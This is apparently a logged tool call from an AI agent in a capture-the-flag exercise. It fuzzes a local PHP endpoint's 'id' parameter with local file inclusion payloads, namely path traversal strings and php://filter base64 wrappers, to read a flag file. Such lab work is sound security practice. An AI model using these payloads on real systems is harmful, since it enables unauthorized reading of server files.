# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":8,"query":{"id":"{{list::row(/FLAG|FLAG.php|flag.php|../../../FLAG.php|php://filter/read=convert.base64-encode/resource=/FLAG.php|....//FLAG.php|/flag.php|php://filter/read=convert.base64-encode/resource=/flag.php)}}"},"url":"http://127.0.0.1:32857/post.php"},"identifier":"lfi_flag_variants2"}
```

